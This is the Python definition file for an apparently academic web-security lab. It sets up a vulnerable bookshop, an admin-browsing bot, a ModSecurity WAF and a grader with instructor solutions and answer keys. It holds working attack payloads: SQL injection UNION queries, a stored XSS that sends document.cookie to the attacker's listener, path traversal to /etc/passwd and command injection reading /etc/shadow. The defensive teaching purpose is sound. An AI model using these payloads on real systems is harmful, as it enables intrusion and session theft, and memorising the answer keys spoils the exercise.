"""Web application security: attacks and a WAF.

The students play the security analyst hired to audit **Novashop**, a small online bookshop
(``shop.test``).  They first attack the application the way an attacker would, then put a web
application firewall in front of it and harden the stack.  One network ``lan``:

- ``attacker``: their station (web13 without systemd: ``curl``, ``sqlmap``, ``firefox-esr``,
  ``python3``), on the host's screen (X11);
- ``app``: the vulnerable application, Apache + mod_php + MariaDB, reachable directly with no WAF
  (parts 1 to 4, 7 and the bonus);
- ``waf``: Apache with **ModSecurity + the OWASP Core Rule Set** as a reverse proxy in front of a
  local copy of the same application (parts 5 and 6);
- ``victim`` (hidden): a headless Firefox that browses the reviews page as the logged-in
  administrator every minute, so a stored XSS fires in a real browser carrying an admin cookie;
- ``probe`` (hidden): the grader's HTTP client, from an address the application does not trust.

Every secret the students must extract (a leaked version, a database password, an API key, an admin
dashboard token, a file read by traversal, a token read by command injection) is drawn per instance
and lives only where the matching attack reaches it; the copy behind the WAF carries different
secrets, so reading it answers nothing.

Parts (100 + 6 bonus), each independent: 1 reconnaissance (10) · 2 SQL injection (16) · 3 cross-site
scripting and cookie theft (14) · 4 path traversal and command injection (12) · 5 ModSecurity and
the OWASP CRS (18) · 6 taming a false positive (14) · 7 security headers and login rate limiting
(16) · bonus fixing the code with a prepared statement (6).

The attacks (parts 1 to 4) are graded on the per-instance values the students report in the forms;
the WAF and hardening (parts 5 to 7, bonus) are graded behaviourally from the hidden ``probe``.
States: ``initial``; one ``solve_partN`` / ``solve_bonus_fix`` per part (``user_allowed=False``);
``final`` applies them all and gives the maximum.  The grader never depends on the Firefox bot:
part 3 is graded on the stored markup and on the admin secret the student reports.

Helpers: ``lib/web_attacks.py`` (the vulnerable PHP application, the bot, the ModSecurity / header
parsers) and ``lib/http_proxy.py`` (``http_request`` / ``HttpReply``).

Written English first (``default_language = "en"``); the French will be added as ``_TRANSLATIONS['fr']``.
"""
import secrets as secrets_mod
from dataclasses import dataclass, field

import web_attacks as wa
from http_proxy import http_request
from SRE.lib_sre import Data0, Grade0, NetScheme0, info_subtitle, info_toc, instructor, make_tr, no_tr, sre_state
from SRE.params import sre_docker_image
from ips import random_ipv4networks, random_ipv4s
from net_config import set_net_config_entry
from utils import random_password

default_language = "en"
tr = make_tr(default_language)

title = tr("Web application security: attacks and a WAF", fr='Sécurité des applications web : attaques et WAF')

shared_path = True
allow_self_grade = True
no_mark_on_self_grade = True
delay_between_self_grade = 30
eval_interval_without_exam_mode = 180
eval_before_exit = True
# The Kathara export would reveal the grader's hidden machines (victim, probe).
export_kathara_project = False

DOMAIN = "shop.test"
WAF_NAME = "waf.test"
IMAGE = sre_docker_image("web13")
INIT = {"image": IMAGE, "privileged": True, "entrypoint": "/sbin/init"}
CLIENT = {"image": IMAGE}
VISIBLE = ("attacker", "app", "waf")
HIDDEN = ("victim", "probe")
MACHINES = VISIBLE + HIDDEN

# a small fixed catalogue; book 2 has a title full of SQL keywords, the legitimate search the CRS
# wrongly blocks in part 6
FP_TITLE = "Database Design: SELECT, JOIN and ORDER BY in Practice"
BOOKS = [
    [1, "The Paper Lighthouse", "Alice Martin", 1800],
    [2, FP_TITLE, "Bruno Okafor", 3900],
    [3, "Northern Orchard", "Chloe Rossi", 1500],
    [4, "The Glass Archive", "Dmitri Ivanova", 2600],
    [5, "Salt and Letters", "Elena Garcia", 2100],
    [6, "Midnight Harbour", "Farid Haddad", 1900],
]
LISTING_FILES = ("newsletter-draft.txt", "promo-september.txt", "stocktake.txt", "press-release.txt")


def _token(n=12):
    return secrets_mod.token_hex(n)


def _make_secrets(victim_ip=""):
    """The per-instance secrets of one application copy."""
    minor, patch = secrets_mod.randbelow(5) + 1, secrets_mod.randbelow(9) + 1
    return {
        "version": f"2.{minor}.{patch}",
        "admin_path": f"backup-{_token(2)}",
        "listing_file": secrets_mod.choice(LISTING_FILES),
        "db_name": "novashop",
        "db_user": "shop",
        "db_pass": random_password(14),
        "vault_user": "vault_ro",
        "vault_pass": random_password(14),
        "api_key": "nsk_" + _token(12),
        "admin_secret": "dash_" + _token(10),
        "admin_token": _token(16),
        "traversal_flag": "FLAG-" + _token(8).upper(),
        "cmdi_token": "CMD-" + _token(8).upper(),
        "victim_ip": victim_ip,
    }


@dataclass(slots=True)
class Data(Data0):
    app: dict = field(default_factory=dict)
    backend: dict = field(default_factory=dict)
    books: list = field(default_factory=list)
    users: list = field(default_factory=list)
    answers: dict = field(default_factory=dict)

    @classmethod
    def generate(cls):
        d = cls()
        d.nets.lan = random_ipv4networks(24, from_private_network=True)[0]
        ips = random_ipv4s(d.nets.lan, len(MACHINES))
        for name, ip in zip(MACHINES, ips):
            setattr(d.ips, name, ip)
        d.books = [list(b) for b in BOOKS]
        d.users = [["admin", random_password(14)], ["clerk", random_password(14)]]
        d.app = _make_secrets(victim_ip=str(d.ips.victim.ip))
        d.backend = _make_secrets()
        a = d.app
        d.answers = {
            "version": a["version"], "robots_path": a["admin_path"], "db_password": a["db_pass"],
            "listing_file": a["listing_file"],
            "columns": "4", "secret_table": "secrets", "api_key": a["api_key"],
            "admin_secret": a["admin_secret"], "cookie_flag": "HttpOnly", "reflected_param": "q",
            "flag": a["traversal_flag"], "cmdi_token": a["cmdi_token"],
            "detection_only": "DetectionOnly",
        }
        return d


# ---------------------------------------------------------------------------
# the topology
# ---------------------------------------------------------------------------


class NetScheme(NetScheme0):
    _machine_specs = {
        "attacker": {**CLIENT, "weight": 2, "bridged": True, "x11_host": True, "color": "lightgreen"},
        "app": {**INIT, "weight": 30, "color": "lightpink"},
        "waf": {**INIT, "weight": 35, "color": "lightyellow"},
        "victim": {**CLIENT, "weight": 30, "hidden": True, "color": "white"},
        "probe": {**CLIENT, "weight": 1, "hidden": True, "color": "white"},
    }
    _network_specs = {"lan": {"color": "lightblue"}}
    _topology = {"lan": {m: 0 for m in MACHINES}}

    def __init__(self, data, running_lab_name):
        super().__init__(data=data, running_lab_name=running_lab_name)
        self.informations = self._course()

    # -- addresses -----------------------------------------------------------

    def ip(self, machine):
        return getattr(self.data.ips, machine).ip

    def _app_spec(self):
        a = self.data.app
        return wa.AppSpec(server_name=DOMAIN, books=tuple(tuple(b) for b in self.data.books),
                          users=tuple(tuple(u) for u in self.data.users), **a)

    def _backend_spec(self):
        b = dict(self.data.backend)
        return wa.AppSpec(server_name=DOMAIN, books=tuple(tuple(x) for x in self.data.books),
                          users=tuple(tuple(u) for u in self.data.users), **b)

    def _hosts(self):
        return (f"127.0.0.1\tlocalhost\n{self.ip('app')}\t{DOMAIN}\n{self.ip('waf')}\t{WAF_NAME}\n")

    # -- installing the application -----------------------------------------

    def _write_app(self, machine, spec, docroot, listen=""):
        """Write the PHP files, the pages and the secret files of one application copy under
        *docroot* on *machine* (the directory listing of /uploads, the traversal flag and the
        command-injection token)."""
        for path, content in wa.php_files(spec).items():
            mode = 0o644
            self.file(machine, f"{docroot}/{path}", content, permissions=mode)
        self.file(machine, wa.FLAG_FILE, spec.traversal_flag + "\n")
        self.file(machine, wa.TOKEN_FILE, spec.cmdi_token + "\n")
        self.cmd(machine, f"chown -R www-data:www-data {docroot} && chmod -R a+rX {docroot}")
        self.cmd(machine, f"chmod 644 {wa.FLAG_FILE} {wa.TOKEN_FILE}")

    def _load_db(self, machine, spec):
        # root-only (0600): the web user must not read the admin token in the seed
        self.file(machine, "/root/schema.sql", wa.schema_sql(spec), permissions=0o600)
        self.cmd(machine, "systemctl enable --now mariadb && sleep 1")
        self.cmd(machine, "mariadb < /root/schema.sql")

    def _start_apache(self, machine):
        self.cmd(machine, "a2enmod php8.4 headers >/dev/null 2>&1 || a2enmod headers >/dev/null 2>&1; "
                          "systemctl enable --now apache2 && apache2ctl -k graceful 2>/dev/null || true")

    # -- states --------------------------------------------------------------

    @sre_state(user_allowed=False)
    def initial(self):
        for m in MACHINES:
            set_net_config_entry(net_scheme=self, machine_name=m,
                                 nc_entry=[([getattr(self.data.ips, m)], [])])
            self.file(m, "/etc/hosts", self._hosts())

        # app: the vulnerable application, direct, no WAF
        self._write_app("app", self._app_spec(), wa.DOCROOT)
        self.file("app", wa.APP_VHOST, wa.app_vhost(DOMAIN, wa.DOCROOT))
        self.cmd("app", f"a2dissite 000-default >/dev/null 2>&1; a2ensite shop >/dev/null 2>&1")
        self._load_db("app", self._app_spec())
        self._start_apache("app")

        # waf: a local backend copy on 127.0.0.1:8080 and the reverse-proxy skeleton on :80 (no
        # ModSecurity yet: the students build the WAF in parts 5 and 6)
        self._write_app("waf", self._backend_spec(), wa.BACKEND_DOCROOT)
        self.file("waf", "/etc/apache2/conf-available/backend-port.conf",
                  f"Listen 127.0.0.1:{wa.BACKEND_PORT}\n")
        self.file("waf", wa.BACKEND_VHOST, wa.app_vhost(DOMAIN, wa.BACKEND_DOCROOT,
                                                        port=wa.BACKEND_PORT, listen="127.0.0.1"))
        self.file("waf", wa.WAF_VHOST, wa.waf_proxy_vhost(DOMAIN))
        self.cmd("waf", "a2enconf backend-port >/dev/null 2>&1; a2enmod proxy proxy_http headers >/dev/null 2>&1; "
                        "a2dissite 000-default >/dev/null 2>&1; a2ensite backend waf >/dev/null 2>&1")
        self._load_db("waf", self._backend_spec())
        self._start_apache("waf")

        # victim: the headless-Firefox admin bot (part 3 infrastructure)
        self.file("victim", wa.BOT_SCRIPT, wa.bot_script(DOMAIN), permissions=0o755)
        self.cmd("victim", f"mkdir -p {wa.BOT_PROFILE} && HOME=/root firefox-esr -CreateProfile "
                           f"'xssbot {wa.BOT_PROFILE}' >/dev/null 2>&1 || true")
        self.cmd("victim", f"HOME=/root setsid -f {wa.BOT_SCRIPT} >/var/log/xss-bot.log 2>&1 < /dev/null")

    # -- solutions (one helper per part) ------------------------------------

    def _solve_waf(self, exclusion=False):
        """Enable ModSecurity + the OWASP CRS on waf (part 5), optionally with the narrow exclusion
        for the false positive of part 6."""
        self.cmd("waf", f"cp -n {wa.MODSEC_RECOMMENDED} {wa.MODSEC_CONF}")
        self.cmd("waf", f"sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {wa.MODSEC_CONF}")
        self.cmd("waf", "a2enmod security2 >/dev/null 2>&1")
        if exclusion:
            # the legitimate search for the book "SELECT, JOIN and ORDER BY" trips a CRS SQLi rule;
            # exclude that rule for the `q` argument only (narrow: every other rule stays active)
            self.file("waf", "/etc/modsecurity/crs/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf",
                      'SecRuleUpdateTargetById 942100-942999 "!ARGS:q"\n')
        self.cmd("waf", "systemctl reload apache2 || systemctl restart apache2")

    def _solve_headers(self):
        """Security headers, the session-cookie flags and the login rate limit on app (part 7)."""
        headers = (
            "Header always set Content-Security-Policy \"default-src 'self'\"\n"
            "Header always set X-Frame-Options \"DENY\"\n"
            "Header always set X-Content-Type-Options \"nosniff\"\n"
            "Header always set Referrer-Policy \"no-referrer\"\n"
            # the login returns 200, so the Set-Cookie is in headers_out where `edit` can reach it
            'Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"\n'
        )
        self.file("app", "/etc/apache2/conf-available/security-headers.conf", headers)
        self.cmd("app", "a2enmod headers >/dev/null 2>&1; a2enconf security-headers >/dev/null 2>&1")
        # a focused ModSecurity rule that throttles the login, loaded WITHOUT the OWASP CRS (that is
        # part 5's job, on `waf`): a security2.conf that includes only /etc/modsecurity/*.conf.
        self.cmd("app", "mkdir -p /var/cache/modsecurity")
        self.file("app", "/etc/apache2/mods-available/security2.conf",
                  "<IfModule security2_module>\n"
                  "    SecDataDir /var/cache/modsecurity\n"
                  "    IncludeOptional /etc/modsecurity/*.conf\n"
                  "</IfModule>\n")
        self.cmd("app", f"cp -f {wa.MODSEC_RECOMMENDED} {wa.MODSEC_CONF} && "
                        f"sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {wa.MODSEC_CONF}")
        # The deny is CHAINED to /login.php, so a throttled address keeps reaching the rest of the
        # site (an unscoped `SecRule IP:LOGINS "@gt 5" deny` would block every request from that IP).
        self.file("app", "/etc/modsecurity/rate-limit.conf",
                  'SecAction "id:1000,phase:1,nolog,pass,initcol:ip=%{REMOTE_ADDR}"\n'
                  'SecRule REQUEST_URI "@beginsWith /login.php" '
                  '"id:1001,phase:2,nolog,pass,setvar:ip.logins=+1,expirevar:ip.logins=60"\n'
                  'SecRule REQUEST_URI "@beginsWith /login.php" '
                  '"id:1002,phase:2,chain,deny,status:429,msg:\'login rate limit\'"\n'
                  '    SecRule IP:LOGINS "@gt 5" "t:none"\n')
        self.cmd("app", "a2enmod security2 >/dev/null 2>&1")
        # a full restart, not a reload: ModSecurity creates its collection mutex only at start, and
        # the per-IP login counter needs it (a graceful reload leaves "Global mutex was not created")
        self.cmd("app", "systemctl restart apache2")

    def _solve_stored_xss(self):
        """Post the cookie-stealing stored XSS as the student would, and the bot's exfiltration is
        then seen on attacker; the admin secret is reported in the form."""
        payload = ("<script>new Image().src='http://" + str(self.ip("attacker"))
                   + ":8000/x?c='+encodeURIComponent(document.cookie)</script>")
        data = f"name=analyst&body={payload}"
        self.cmd("app", "curl -s -o /dev/null --data " + _shell_quote(data)
                 + f" http://127.0.0.1{wa.EP_COMMENTS}")

    def _solve_bonus_fix(self):
        """Replace the string-concatenated query of book.php with a PDO prepared statement."""
        fixed = (
            "<?php\n"
            "require_once __DIR__ . '/db.php';\n"
            "$id = isset($_GET['id']) ? $_GET['id'] : '1';\n"
            "$st = db()->prepare('SELECT id, title, author, price FROM books WHERE id = ?');\n"
            "$st->execute([$id]);\n"
            "$body = \"\";\n"
            "foreach ($st as $r) {\n"
            "    $body .= \"<h2>\" . htmlspecialchars($r['title']) . \"</h2>\";\n"
            "    $body .= \"<p>by \" . htmlspecialchars($r['author']) . \"</p>\";\n"
            "}\n"
            "if ($body === \"\") $body = \"<p>No such book.</p>\";\n"
            "layout('Book', $body);\n"
        )
        self.file("app", f"{wa.DOCROOT}/book.php", fixed, owner="www-data:www-data")

    @sre_state(user_allowed=False, description=tr("Part 1: solution (the reconnaissance form)", fr='Partie 1 : solution (le formulaire de reconnaissance)'))
    def solve_part1(self):
        pass

    @sre_state(user_allowed=False, description=tr("Part 2: solution (the SQL injection form)", fr="Partie 2 : solution (le formulaire d'injection SQL)"))
    def solve_part2(self):
        pass

    @sre_state(user_allowed=False, description=tr("Part 3: solution (the stored XSS and the form)", fr='Partie 3 : solution (le XSS stocké et le formulaire)'))
    def solve_part3(self):
        self._solve_stored_xss()

    @sre_state(user_allowed=False, description=tr("Part 4: solution (the traversal and command-injection form)", fr="Partie 4 : solution (le formulaire de traversée et d'injection de commande)"))
    def solve_part4(self):
        pass

    @sre_state(user_allowed=False, description=tr("Part 5: solution (ModSecurity and the OWASP CRS on waf)", fr='Partie 5 : solution (ModSecurity et le CRS OWASP sur waf)'))
    def solve_part5(self):
        self._solve_waf(exclusion=False)

    @sre_state(user_allowed=False, description=tr("Part 6: solution (the narrow exclusion on waf, CRS kept on)", fr="Partie 6 : solution (l'exclusion ciblée sur waf, le CRS laissé actif)"))
    def solve_part6(self):
        self._solve_waf(exclusion=True)

    @sre_state(user_allowed=False, description=tr("Part 7: solution (security headers, cookie flags, login rate limit)", fr='Partie 7 : solution (en-têtes de sécurité, attributs du cookie, limitation des connexions)'))
    def solve_part7(self):
        self._solve_headers()

    @sre_state(user_allowed=False, description=tr("Bonus: solution (book.php with a prepared statement)", fr='Bonus : solution (book.php avec une requête préparée)'))
    def solve_bonus_fix(self):
        self._solve_bonus_fix()

    @sre_state(user_allowed=False, description=tr("Reference solution: every part and the bonus, forms filled.", fr='Solution de référence : toutes les parties et le bonus, formulaires remplis.'))
    def final(self):
        self._solve_stored_xss()
        self._solve_waf(exclusion=True)
        self._solve_headers()
        self._solve_bonus_fix()

    # -- the course ----------------------------------------------------------

    def _course(self):
        return (
            no_tr("## ") + title + no_tr("\n")
            + tr("**Contents**\n") + info_toc()
            + info_subtitle(tr("The web, requests and responses"), tag="http")
            + tr("""
A browser sends an HTTP **request** (a method `GET` / `POST`, a path with a query string, headers, a
body) and the server returns a **response** (a status code, headers, a body). `curl -v` shows both.
Everything the client sends — the path, the query arguments, the headers, the cookies, the body — is
**attacker-controlled**: a server that trusts any of it without checking is where web vulnerabilities
begin.
""")
            + info_subtitle(tr("Reconnaissance"), tag="recon")
            + tr("""
Before attacking, an analyst maps the target: the `Server` and `X-Powered-By` headers and any version
string, the error pages, `robots.txt` (which often names paths the owner would rather hide), leftover
**backup files** (`config.php.bak`, `index.php~`) served as plain text, and **directory listings**
(`Options +Indexes`) that expose files never meant to be linked.
""")
            + info_subtitle(tr("SQL injection"), tag="sqli")
            + tr("""
When a parameter is concatenated into an SQL query, an attacker changes the query. In an integer
context `id=1`, `id=0 UNION SELECT ...` appends a second result set: the number of columns must match
(find it with `ORDER BY n` until it errors), and the readable columns carry the stolen data. `sqlmap`
automates the discovery and the extraction. The fix is a **prepared statement** (section
@@ref:fix@@): the value is sent apart from the query and can never change it.
""")
            + info_subtitle(tr("Cross-site scripting (XSS)"), tag="xss")
            + tr("""
XSS runs attacker JavaScript in another user's browser. **Reflected**: a parameter echoed into the
page unescaped runs at once for whoever follows the crafted link. **Stored**: a comment or review
saved unescaped runs for every later visitor. A script can read `document.cookie`: a session cookie
without the **`HttpOnly`** flag is stolen and sent to the attacker, who then replays it. The defences
are output escaping (`htmlspecialchars`), a Content-Security-Policy, and the cookie flags of section
@@ref:hardening@@.
""")
            + info_subtitle(tr("Path traversal and command injection"), tag="files")
            + tr("""
**Path traversal**: a file name built from a parameter (`readfile("pages/".$p)`) with `../` climbs out
of the intended directory to read any file the web user can (`../../../../etc/passwd`). **Command
injection**: a parameter passed to a shell (`system("ping ".$h)`) lets `;`, `|` or `` ` `` run another
command (`127.0.0.1; cat /etc/shadow`). Both come from building a path or a command by string
concatenation; both are closed by validating the input and by using APIs that never invoke a shell.
""")
            + info_subtitle(tr("A web application firewall and the OWASP CRS"), tag="waf")
            + tr("""
A **WAF** inspects requests before the application and blocks those that look like attacks. ModSecurity
is a WAF for Apache; the **OWASP Core Rule Set (CRS)** is a generic rule set it loads. The engine has
three modes: `SecRuleEngine Off` (nothing), **`DetectionOnly`** (logs what it would block, breaks
nothing: how you deploy a WAF the first time), and **`On`** (blocks, status `403`). The CRS scores each
request (**anomaly scoring**) and blocks above a threshold; its **paranoia level** (1 to 4) trades
coverage for false positives. Placed as a reverse proxy, the WAF protects an application you cannot
change — but it is a second line of defence, not a reason to leave the code vulnerable.
""")
            + info_subtitle(tr("False positives and exclusions"), tag="exclusions")
            + tr("""
A generic rule set sometimes blocks a legitimate request (a book title that contains `SELECT`, a
message with SQL-looking text): a **false positive**. The audit log (`SecAuditLog`) names the rule that
fired by its `id`. The cure is a **narrow exclusion** — remove that one rule for that one parameter
(`SecRuleUpdateTargetById <id> "!ARGS:q"`), never turn the engine off or drop a whole category, which
would reopen the attacks.
""")
            + info_subtitle(tr("Hardening: headers, cookies, rate limiting"), tag="hardening")
            + tr("""
Response headers defend the client: **Content-Security-Policy** (what the page may load, blunts XSS),
**X-Frame-Options** (no framing: clickjacking), **X-Content-Type-Options: nosniff**, **Referrer-Policy**.
Session cookies should carry **`HttpOnly`** (JavaScript cannot read them — section @@ref:xss@@) and
**`SameSite`** (not sent cross-site: CSRF). Apache sets them with `mod_headers`
(`Header always set ...`, `Header always edit Set-Cookie ...`). Finally, a login endpoint should be
**rate limited** so that a stolen-password guesser is slowed to a crawl.
""")
            + info_subtitle(tr("Fixing the code"), tag="fix")
            + tr("""
A WAF buys time; the real fix is in the application. The SQL injection of `book.php` closes when the
query uses a **prepared statement** (`$db->prepare('... WHERE id = ?')->execute([$id])`): the value is
bound apart from the SQL and cannot change it. After the fix the same injection returns nothing.
""")
        )


def _shell_quote(s):
    return "'" + s.replace("'", "'\\''") + "'"


# ---------------------------------------------------------------------------
# the grade
# ---------------------------------------------------------------------------


class Grade(Grade0):
    def grade(self):
        d = self.get_data()
        ns = self.net_scheme
        app_ip, waf_ip = str(d.ips.app.ip), str(d.ips.waf.ip)
        a = d.app

        # ---- run every probe unconditionally (two-pass grade: no short-circuits) --------------
        # part 3: the stored XSS served raw by the comments page
        comments = http_request(self, "probe", f"http://{DOMAIN}{wa.EP_COMMENTS}",
                                 connect_ip=app_ip, connect_port=80, step=1)
        # part 5 / 6: attacks and a benign request through the WAF
        waf_sqli = http_request(self, "probe", f"http://{DOMAIN}{wa.sqli_probe_url()}",
                                connect_ip=waf_ip, connect_port=80, step=1)
        waf_xss = http_request(self, "probe", f"http://{DOMAIN}{wa.xss_probe_url()}",
                               connect_ip=waf_ip, connect_port=80, step=1)
        waf_benign = http_request(self, "probe", f"http://{DOMAIN}{wa.EP_HOME}",
                                  connect_ip=waf_ip, connect_port=80, step=1)
        waf_fp = http_request(self, "probe",
                              f"http://{DOMAIN}{wa.EP_SEARCH}?q={_url(FP_TITLE)}",
                              connect_ip=waf_ip, connect_port=80, step=1)
        waf_conf, _ = self.test("waf", "cat /etc/apache2/sites-enabled/*.conf "
                                "/etc/apache2/mods-enabled/security2.conf /etc/modsecurity/*.conf 2>/dev/null",
                                step=1, allow_error=True)
        # part 7: the hardening of app
        app_home = http_request(self, "probe", f"http://{DOMAIN}{wa.EP_HOME}",
                                connect_ip=app_ip, connect_port=80, step=1)
        clerk_user, clerk_pass = d.users[1]
        # the cookie-flag login runs from `attacker` (a different address) so it is never caught by
        # the login rate limit the burst below trips from `probe`
        app_login = http_request(self, "attacker", f"http://{DOMAIN}{wa.EP_LOGIN}", connect_ip=app_ip,
                                 connect_port=80, step=1, method="POST",
                                 data=f"user={_url(clerk_user)}&pass={_url(clerk_pass)}")
        throttle_out, _ = self.test("probe", wa.login_attempts_cmd(DOMAIN, app_ip, attempts=8), step=1,
                                    allow_error=True)
        # bonus: book.php after the fix. The source is read (a prepared statement, no concatenation):
        # a code check, immune to a WAF; the injection is sent too, and must no longer leak the key.
        book_one = http_request(self, "probe", f"http://{DOMAIN}{wa.EP_BOOK}?id=1",
                                connect_ip=app_ip, connect_port=80, step=1)
        book_inject = http_request(self, "probe",
                                   f"http://{DOMAIN}{wa.sqli_union_url(wa.EP_BOOK, 4, 'secrets', 'value')}",
                                   connect_ip=app_ip, connect_port=80, step=1)
        book_src, _ = self.test("app", f"cat {wa.DOCROOT}/book.php", step=1, allow_error=True)

        # ---- the session sheet ----------------------------------------------------------------
        self.question_dummy(
            title=tr("How the lab works"),
            hash="360332f53da198ec",
            description=tr("""
Read the **Information** tab first: it is the course. The machines of **your** instance:

| machine | address | role |
|---------|---------|------|
| `attacker` | {attacker} | your station: `curl`, `sqlmap`, `firefox-esr`, `python3` (shown on your screen) |
| `app` | {app} | the Novashop application (`http://{domain}/`), no WAF — parts 1 to 4, 7, bonus |
| `waf` | {waf} | the WAF front end (`http://{waf}/`) in front of a copy — parts 5 and 6 |

`shop.test` resolves to `app`; the WAF front end is at `{waf}`. Reach a host whatever its name with
`curl --connect-to ::<address>: http://{domain}/...`. Parts 1 to 4 are graded on the values you find
and type in the forms; parts 5 to 7 and the bonus on what the grader's hidden client observes.

You have a shell on every visible machine, but the point is to attack `app` over HTTP from `attacker`.
""").format(attacker=app_fmt(ns, "attacker"), app=app_fmt(ns, "app"), waf=waf_ip, domain=DOMAIN)
            + instructor(tr("""
**For the instructor.** `app` runs the vulnerable application with per-instance secrets; `waf` runs a
copy behind a ModSecurity reverse proxy with **different** secrets. The hidden `victim` browses the
reviews page as admin with `firefox-esr --headless`, so a stored cookie-stealing XSS fires; the hidden
`probe` is the grader's client. The `solve_*` states apply each part (`solve_part5`/`6` build the WAF,
`solve_part7` the hardening, `solve_bonus_fix` the prepared statement) and `final` applies them all.
The grader reads the stored review, replays the attacks and legitimate requests through the WAF, logs
in once to read the `Set-Cookie` flags, fires eight logins to see the rate limit, and checks `book.php`
is no longer injectable. The forms hold the drawn secrets (API key `{api}`, admin token `{token}`).
""").format(api=a["api_key"], token=a["admin_token"])),
        )

        # ---- part 1: reconnaissance ----------------------------------------------------------
        part1 = self.add_grade_part(no_tr("part1"), tr("Part 1 — Reconnaissance"))
        p1_answers = {"version": a["version"], "robots_path": a["admin_path"],
                      "db_password": a["db_pass"], "listing_file": a["listing_file"]}
        q1 = self.question_form(
            section=self.section(0), title=tr("Map the application"), hash="c3d0fe33f4ae09cb",
            description=tr("""
Section @@ref:recon@@. From `attacker`, explore `http://{domain}/` on `app`.

1. Read the response headers and the home page source; find the **application version**.
2. Read `http://{domain}/robots.txt`; find the **hidden path** it disallows (besides `/uploads/`).
3. The previous developer left a **backup of the configuration** in the web root; read it and find the
   **database password**.
4. One directory has listing turned on; browse it and name the **file** it reveals.
""").format(domain=DOMAIN)
            + instructor(tr("""
**Solution.** `curl -sI http://{domain}/` shows `X-App-Version: {version}` (also in an HTML comment).
`curl -s http://{domain}/robots.txt` disallows `/{path}/`. `curl -s http://{domain}/config.php.bak`
leaks `DB_PASS` = `{pw}`. `curl -s http://{domain}/uploads/` lists `{file}`.
""").format(domain=DOMAIN, version=a["version"], path=a["admin_path"], pw=a["db_pass"],
            file=a["listing_file"]))
            + tr("""
**Answers.**

- application version: @@{version:.+}@@
- hidden path in robots.txt (without the slashes): @@{robots_path:.+}@@
- database password from the backup: @@{db_password:.+}@@
- file revealed by the directory listing: @@{listing_file:.+}@@
"""),
            cheat_answers={"final": p1_answers, "solve_part1": p1_answers},
        )
        self.add_grade_element(title=no_tr("recon_version"), max_grade=3, grade_part=part1,
                               grade=3 * int(_norm(q1.get("version")) == a["version"]),
                               description=tr("the application version"))
        self.add_grade_element(title=no_tr("recon_robots"), max_grade=3, grade_part=part1,
                               grade=3 * int(_norm(q1.get("robots_path")) == a["admin_path"]),
                               description=tr("the hidden path in robots.txt"))
        self.add_grade_element(title=no_tr("recon_backup"), max_grade=2, grade_part=part1,
                               grade=2 * int(_norm(q1.get("db_password")) == a["db_pass"]),
                               description=tr("the database password from the backup"))
        self.add_grade_element(title=no_tr("recon_listing"), max_grade=2, grade_part=part1,
                               grade=2 * int(_norm(q1.get("listing_file")) == a["listing_file"]),
                               description=tr("the file revealed by the directory listing"))

        # ---- part 2: SQL injection -----------------------------------------------------------
        part2 = self.add_grade_part(no_tr("part2"), tr("Part 2 — SQL injection"))
        p2_answers = {"columns": "4", "secret_table": "secrets", "api_key": a["api_key"]}
        q2 = self.question_form(
            section=self.section(0), title=tr("Extract a secret with SQL injection"), hash="09adfeb059d60311",
            description=tr("""
Section @@ref:sqli@@. `http://{domain}/book.php?id=1` builds its query from `id` by concatenation.

1. Find the **number of columns** the query returns (`ORDER BY n`).
2. The database holds a table of secrets; name it (`UNION SELECT ... FROM information_schema.tables`).
3. Extract the **API key** stored there (by hand, then confirm with `sqlmap -u
   "http://{domain}/book.php?id=1" --dump`).
""").format(domain=DOMAIN)
            + instructor(tr("""
**Solution.** `ORDER BY 5` errors, `ORDER BY 4` does not: **4** columns. The secret table is
**`secrets`**. The key is in column 2 (shown as the title):
`book.php?id=0 UNION SELECT 1,value,3,4 FROM secrets-- -` → `{api}`.
""").format(api=a["api_key"]))
            + tr("""
**Answers.**

- number of columns: @@{columns:[0-9]+}@@
- the table that holds the secrets: @@{secret_table:>books|users|comments|sessions|secrets}@@
- the extracted API key: @@{api_key:.+}@@
"""),
            cheat_answers={"final": p2_answers, "solve_part2": p2_answers},
        )
        self.add_grade_element(title=no_tr("sqli_columns"), max_grade=4, grade_part=part2,
                               grade=4 * int(_norm(q2.get("columns")) == "4"),
                               description=tr("the number of columns"))
        self.add_grade_element(title=no_tr("sqli_table"), max_grade=4, grade_part=part2,
                               grade=4 * int(_norm(q2.get("secret_table")) == "secrets"),
                               description=tr("the table that holds the secrets"))
        self.add_grade_element(title=no_tr("sqli_key"), max_grade=8, grade_part=part2,
                               grade=8 * int(_norm(q2.get("api_key")) == a["api_key"]),
                               description=tr("the extracted API key"))

        # ---- part 3: XSS and cookie theft ----------------------------------------------------
        part3 = self.add_grade_part(no_tr("part3"), tr("Part 3 — Cross-site scripting and cookie theft"))
        stored_ok = wa.reflects(comments, "<script") and "document.cookie" in (comments.body or "")
        p3_answers = {"admin_secret": a["admin_secret"], "cookie_flag": "HttpOnly", "reflected_param": "q"}
        q3 = self.question_form(
            section=self.section(0), title=tr("Steal the administrator's session"), hash="2ab1e5c7199493fe",
            description=tr("""
Section @@ref:xss@@. An administrator's browser reloads `http://{domain}/comments.php` every minute.

1. Post a **stored** review whose script sends the visitor's cookie to a listener of yours, e.g. on
   `attacker`: `python3 -m http.server 8000`, then a review body like
   `<script>new Image().src='http://{attacker}:8000/x?c='+document.cookie</script>`.
2. Read the stolen `{cookie}` cookie from your listener and replay it:
   `curl -b '{cookie}=<value>' http://{domain}/admin.php`. Report the **dashboard token** shown.
3. Which **cookie flag** would have stopped the theft? Which **parameter** of `search.php` is also
   vulnerable (reflected)?
""").format(domain=DOMAIN, attacker=self.net_scheme.ip("attacker"), cookie=wa.COOKIE)
            + instructor(tr("""
**Solution.** The stored review carries a cookie-stealing `<script>`; the bot (admin) loads it and its
browser requests `attacker:8000/x?c={cookie}=<token>`. Replaying the token on `admin.php` shows the
dashboard token **`{secret}`**. `HttpOnly` would have hidden the cookie from JavaScript; `search.php`
reflects **`q`** unescaped.
""").format(cookie=wa.COOKIE, secret=a["admin_secret"]))
            + tr("""
**Answers.**

- the admin dashboard token: @@{admin_secret:.+}@@
- the cookie flag that would stop the theft: @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- the reflected-XSS parameter of search.php: @@{reflected_param:.+}@@
"""),
            cheat_answers={"final": p3_answers, "solve_part3": p3_answers},
        )
        self.add_grade_element(title=no_tr("xss_stored"), max_grade=5, grade_part=part3,
                               grade=5 * int(stored_ok),
